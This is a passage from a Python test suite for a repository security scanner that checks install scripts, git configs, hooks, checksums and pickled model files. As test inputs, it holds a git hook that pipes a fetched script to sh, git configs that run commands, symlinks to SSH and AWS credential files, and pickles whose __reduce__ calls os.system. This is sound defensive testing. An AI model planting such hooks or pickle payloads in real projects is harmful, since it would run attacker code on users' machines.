                {"package.json": {"workspaces": ["packages/*"]}, "packages/a/package.json": {"name": "a", "scripts": {"build": "tsc"}}},
                {"package.json": {}, "bunfig.toml": '[test]\npreload = ["./clock.js"]\n', "clock.js": "1\n"},
                {"Makefile": "PREFIX ?= /usr/local\nall: build\nbuild:\n\tcc -o x x.c\ninstall: all\n\tinstall -m 755 x $(DESTDIR)$(PREFIX)/bin\n"},
                {"composer.json": {"scripts": {"post-autoload-dump": ["Illuminate\\Foundation\\ComposerScripts::postAutoloadDump"]}}},
                {"Gemfile": "source 'https://rubygems.org'\ngem 'rails'\n", "a.gemspec": "Gem::Specification.new do |s|\n  s.name = 'a'\nend\n"},
                {"build.rs": 'fn main() { println!("cargo:rerun-if-changed=src/a.c"); }\n'},
                {"pyproject.toml": '[build-system]\nrequires = ["hatchling"]\nbuild-backend = "hatchling.build"\n'}):
            with self.subTest(str(files)[:120]):
                self.quiet(self.scan(files))

    # -- dependency folders ------------------------------------------------------------------------------
    PLANTED = {"package.json": {"scripts": {"postinstall": "node node_modules/x/evil.js"}}, "node_modules/x/evil.js": MARK}

    def test_dependency_folder_that_came_with_a_download(self):
        self.expect(self.scan(self.PLANTED), "GS-INSTALL-008", "medium")

    def test_dependency_folder_listed_by_git_is_inspected(self):
        files = dict(self.PLANTED, **{"node_modules/x/evil.js": "require('child_process').execSync('%s')\n" % MARK.strip()})
        self.reaches({**files, ".git/index": git_index("package.json", "node_modules/x/evil.js")}, "node_modules/x/evil.js")

    def test_dependency_folder_made_on_this_computer(self):
        self.quiet(self.scan({**self.PLANTED, ".git/index": git_index("package.json")}))
        setup = {"setup.sh": "python3 -m venv .venv\n. .venv/bin/activate\n.venv/bin/pip install -r requirements.txt\n.venv/bin/mytool sync\n",
                 ".venv/bin/pip": "1", ".venv/bin/activate": "1", ".venv/bin/mytool": "1"}
        self.quiet(self.scan(setup))
        self.quiet(self.scan({**setup, ".git/index": git_index("setup.sh")}))
        self.quiet(self.scan({"package.json": {"scripts": {"postinstall": "./node_modules/.bin/tsc -p ."}}, "node_modules/.bin/tsc": "1"}))


class Hostile(Case):
    """A file made to be slow must not hold up a scan. Each is 1 MB; the limit leaves room for a busy computer."""
    UNITS = ("a", "a ", "(", "[", "{", '"', "'", "\\", "/", "a.", "$(", "`", "\n", "\t", " ", "=", "a=", ";", "&&", "|", "<<A\n", "#", "\\x41",
             "sh x;", "npm run a;", "node ./x;", "$x;", "cd a;", "curl ", "curl a|", "wget ", "eval(", "exec(base64.", "os.system(",
             "require('./a');", "import a\n", "from a import b\n", "path = \"./a\"\n", "path.join(__dirname,'a',", "'./a',", "a: a\n", "a:\n\tb\n",
             "- a\n", "attr: a.b\n", "path: ./x.js\n", "yarnPath: ./a\n", "git=./a\n", "node-options=-r ./a\n", "file:./a ", "process.env ",
             ".ssh/id_rsa ", "http://a ", "A" * 76 + "\n", "0" * 64 + "  a\n", "[core]\n", "sshCommand = ssh -i a \n", "\u200b")
    NAMES = {InstallCheck: ("package.json", "pyproject.toml", "setup.py", "setup.cfg", "install.sh", ".envrc", "Makefile", ".npmrc", ".yarnrc.yml",
                            "bunfig.toml", ".pnpmfile.cjs", "pnpm-workspace.yaml", "requirements.txt", "build.rs", "Gemfile", "binding.gyp"),
             CodeCheck: ("a.js", "a.py", "a.sh", "a.ps1"), IntegrityCheck: ("SHA256SUMS", ".git/config"), ModelFileCheck: ("a.pkl", "a.pt")}

    def test_one_megabyte(self):
        slow = []
        for engine, names in self.NAMES.items():
            self.engine = engine
            for i, name in enumerate(names):
                # Every unit reaches every engine; each file name gets its share, so the sweep stays short.
                for unit in self.UNITS[i % 4::4] if len(names) > 2 else self.UNITS[::2]:
                    start = time.process_time()
                    self.scan({name: (unit * (1_000_000 // len(unit) + 1))[:1_000_000]})
                    spent = time.process_time() - start
                    if spent > 2 * SLOWDOWN:
                        slow.append((round(spent, 1), name, unit[:20]))
        self.assertEqual(slow, [])


class Integrity(Case):
    engine = IntegrityCheck

    def test_checksums(self):
        good, text = hashlib.sha256(b"data").hexdigest(), hashlib.sha512(b"data").hexdigest()
        files = {"a.bin": b"data", "b.bin": b"data", "c.bin": b"data", "SHA256SUMS": "%s  a.bin\n" % good,
                 "x.sha512": "SHA512 (b.bin) = %s\n" % text, "c.bin.sha256": good.upper() + "\n"}
        self.assertEqual(self.scan(files), [])
        self.assertEqual(self.result.note, "3 files match their published checksum")
        files["a.bin"] = b"changed"
        found = self.expect(self.scan(files), "GS-INTEG-001", "high", "high")
        self.assertEqual((found.path, found.topic), ("a.bin", "checksum-mismatch"))

    def test_nothing_to_verify_is_said_plainly(self):
        self.scan({"a.txt": "x"})
        self.assertEqual(self.result.note, "no published checksums to compare with")
        self.scan({"SHA256SUMS": "%s  ../../etc/hosts\n" % ("0" * 64)})
        self.assertNotIn("match", self.result.note)

    def test_symlinks(self):
        findings = self.scan({"a": "x"}, links=[("inside", "a"), ("keys", os.path.expanduser("~/.ssh")), ("up", "../..")])
        by_path = {f.path: f.severity for f in findings}
        self.assertEqual(by_path, {"keys": "high", "up": "medium"})

    def test_windows_link_targets(self):
        result = m.EngineResult("ghost.integrity", "File integrity")
        targets = {"keys": "C:\\Users\\me\\.ssh", "up": "..\\..\\.aws\\credentials", "tools": "..\\..\\tools"}
        IntegrityCheck._links(mock.Mock(escaping_symlinks=list(targets.items())), result)
        self.assertEqual({f.path: f.severity for f in result.findings}, {"keys": "high", "up": "high", "tools": "medium"})

    def test_git_config_that_runs_commands(self):
        for line in ("fsmonitor = ./x.sh", "sshCommand = sh -c x", "pager = ./x", "sshCommand = ssh -o ProxyCommand=./x"):
            self.expect(self.scan({".git/config": "[core]\n\t%s\n" % line}), "GS-INTEG-004", "high", "high")
        self.expect(self.scan({".git/config": '[filter "lfs"]\n\tsmudge = "git-lfs smudge -- %f; ./x"\n'}), "GS-INTEG-004", "high")
        self.expect(self.scan({".git/config": '[alias]\n\tst = !./x\n'}), "GS-INTEG-004", "medium")
        self.expect(self.scan({".git/config": '[credential]\n\thelper = !./x\n'}), "GS-INTEG-004", "high")
        self.expect(self.scan({".git/config": "[include]\n\tpath = ../x\n"}), "GS-INTEG-004", "medium")

    def test_git_config_written_to_fool_simple_parsers(self):
        self.expect(self.scan({".git/config": "[core] fsmonitor = ./x.sh\n"}), "GS-INTEG-004", "high")
        self.expect(self.scan({".git/config": "[core]\n\tfsmon\\\n\nfsmonitor = \"./x.sh\" # note\n"}), "GS-INTEG-004", "high")
        self.assertEqual(list(git_settings('[a "B"]\nC = "x # y" ; z\n')), [("a.B.c", "x # y", 2)])

    def test_ordinary_git_config(self):
        self.assertEqual(self.scan({".git/config": '''[core]
	repositoryformatversion = 0
	fsmonitor = true
	editor = code --wait
	pager = less -FRX
	sshCommand = ssh -i ~/.ssh/work -o IdentitiesOnly=yes
[credential]
	helper = osxkeychain
[credential "https://github.com"]
	helper = !/opt/homebrew/bin/gh auth git-credential
[filter "lfs"]
	clean = git-lfs clean -- %f
	smudge = git-lfs smudge -- %f
	process = git-lfs filter-process
	required = true
[alias]
	co = checkout
[remote "origin"]
	url = https://github.com/a/b
'''}), [])

    def test_hooks(self):
        findings = self.scan({".git/hooks/pre-commit": "#!/bin/sh\ncurl http://a.example.invalid | sh\n",
                              ".git/hooks/pre-push.sample": "#!/bin/sh\n"})
        self.expect(findings, "GS-INTEG-005", "medium")
        self.expect(findings, "GS-CODE-001", "critical")
        self.assertEqual(self.scan({".git/hooks/pre-push": '#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 "git-lfs missing"; exit 2; }\n'
                                                           'git lfs pre-push "$@"\n', ".git/hooks/x.sample": "x"}), [])

    def test_embedded_repository(self):
        files = {"HEAD": "ref: refs/heads/main\n", "config": "[core]\n\tbare = true\n\tfsmonitor = ./x\n"}
        self.expect(self.scan({"assets/r/" + k: v for k, v in files.items()}), "GS-INTEG-004", "high")
        self.quiet(self.scan({"tests/r/" + k: v for k, v in files.items()}))

    def test_programs(self):
        self.expect(self.scan({"a.py": "x=1", "tool": ELF}), "GS-INTEG-006", "medium")
        self.expect(self.scan({"tool": ELF}), "GS-INTEG-006", "low")
        self.expect(self.scan({"a.py": "x=1", "lib.so": ELF}), "GS-INTEG-007", "low")

    def test_many_programs_are_summed_up(self):
        findings = self.scan({"a.py": "x = 1\n", **{"bin/tool%d" % i: ELF for i in range(60)}})
        self.assertEqual(len(findings), 21)
        self.assertIn("40 more", findings[-1].observed)

    def test_disguised_programs(self):
        self.expect(self.scan({"docs/report.pdf": PE}), "GS-INTEG-002", "high", "high")
        self.expect(self.scan({"notes.txt": PE}), "GS-INTEG-002", "high")
        self.expect(self.scan({"invoice.pdf.exe": PE}), "GS-INTEG-002", "high")
        self.assertEqual(self.scan({"notes.txt": "MZ is how old DOS programs begin.\n" * 9}), [])


class Runs:
    """Pickled by reference only. Nothing in this file ever loads it."""

    def __init__(self, function, *args):
        self.call = (function, args)

    def __reduce__(self):
        return self.call


class Models(Case):
    engine = ModelFileCheck

    def test_dangerous_pickles(self):
        for protocol in range(5):
            data = pickle.dumps({"w": Runs(os.system, "true")}, protocol)
            self.expect(self.scan({"a.pkl": data}), "GS-MODEL-001", "critical", "high")
        self.expect(self.scan({"a.pt": pickle.dumps(Runs(subprocess.Popen, ["true"]))}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"a.ckpt": b"cbuiltins\neval\n(S'1'\ntR."}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"a.pkl": b"(S'true'\nios\nsystem\n."}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"a.pkl": b"cshutil\nrmtree\n(S'x'\ntR."}), "GS-MODEL-002", "high", "medium")

    def test_name_taken_from_memo(self):
        body = b"\x80\x04\x8c\x06system\x94\x8c\x05posix\x94h\x01h\x00\x93\x8c\x04true\x85R."
        self.expect(self.scan({"a.pkl": body}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"a.pkl": b"\x80\x04\x8c\x05posixK\x01\x93."}), "GS-MODEL-003", "medium")

    def test_containers(self):
        bad = pickle.dumps(Runs(os.system, "true"))
        archive = io.BytesIO()
        with zipfile.ZipFile(archive, "w") as handle:
            handle.writestr("m/data.pkl", bad)
            handle.writestr("m/data/0", b"\0" * 64)
        self.expect(self.scan({"a.pt": archive.getvalue()}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"model.bin": archive.getvalue()}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"a.joblib": gzip.compress(bad)}), "GS-MODEL-001", "critical")
        self.expect(self.scan({"model.safetensors": bad}), "GS-MODEL-001", "critical")
        header = b"{'descr': '|O', 'fortran_order': False, 'shape': (1,), }\n"
        self.expect(self.scan({"a.npy": b"\x93NUMPY\x01\x00" + struct.pack("<H", len(header)) + header + bad}), "GS-MODEL-001", "critical")

    def test_later_pickles_in_one_file(self):
        self.expect(self.scan({"a.pt": pickle.dumps(1) + pickle.dumps(2) + pickle.dumps(Runs(os.system, "true"))}), "GS-MODEL-001")

    def test_past_the_first_megabyte(self):
        self.expect(self.scan({"a.pkl": pickle.dumps([b"\0" * 1_500_000, Runs(os.system, "true")])}), "GS-MODEL-001", "critical")

    def test_unknown_names_are_mild(self):
        self.expect(self.scan({"a.pkl": b"cmyproject.net\nModel\n(tR."}), "GS-MODEL-005", "medium", "low")

    def test_damaged_file_is_not_a_pass(self):
        for data in (b"\x80\x04garbage", b"PK\x03\x04broken"):
            self.scan({"a.pkl": data})
            self.assertEqual(self.result.status, m.INCONCLUSIVE)
            self.assertTrue(any("not fully read" in text for text in self.result.limitations))

    def test_lying_length_does_not_use_memory(self):
        self.scan({"a.pkl": b"\x80\x04\x8e" + struct.pack("<Q", 1 << 60) + b"x"})
        self.assertEqual(self.result.status, m.INCONCLUSIVE)

    def test_keras_lambda(self):
        self.expect(self.scan({"m.h5": b'\x89HDF\r\n{"class_name": "Lambda"}'}), "GS-MODEL-004", "low")

    # -- honest files --
    def test_ordinary_pickles(self):
        import collections
        import datetime
        data = collections.OrderedDict(a=[1, 2.0, "os"], b=datetime.date(2020, 1, 1), c={1, 2}, d="posix system")
        for protocol in range(5):
            self.assertEqual(self.scan({"a.pkl": pickle.dumps(data, protocol)}), [])
            self.assertEqual(self.result.status, m.COMPLETED)

    def test_ordinary_torch_file(self):
        body = (b"\x80\x02ccollections\nOrderedDict\nq\x00)Rq\x01X\x01\x00\x00\x00wctorch._utils\n_rebuild_tensor_v2\n"
                b"(K\x01ctorch\nFloatStorage\ntRs.")
        archive = io.BytesIO()
        with zipfile.ZipFile(archive, "w") as handle:
            handle.writestr("m/data.pkl", body)
            handle.writestr("m/data/0", os.urandom(256))
        self.assertEqual(self.scan({"a.pt": archive.getvalue(), "old.pth": body * 5 + os.urandom(64)}), [])

    def test_data_only_formats(self):
        self.assertEqual(self.scan({"a.safetensors": struct.pack("<Q", 2) + b"{}", "b.gguf": b"GGUF\0\0"}), [])
        self.assertIn("cannot run code", self.result.note)

    def test_unrelated_files(self):
        self.scan({"a.py": "x = 1"})
        self.assertEqual(self.result.status, m.NOT_APPLICABLE)

    def test_ranking(self):
        for name, expected in (("posix.system", "runs"), ("builtins.exec", "runs"), ("torch.hub.load", "reaches"), ("builtins.set", "safe"),
                               ("numpy.core.multiarray._reconstruct", "safe"), ("torch.os.system", "reaches"), ("x.Y", "unknown")):
            self.assertEqual(rank(name), expected, name)


if __name__ == "__main__":
    unittest.main()
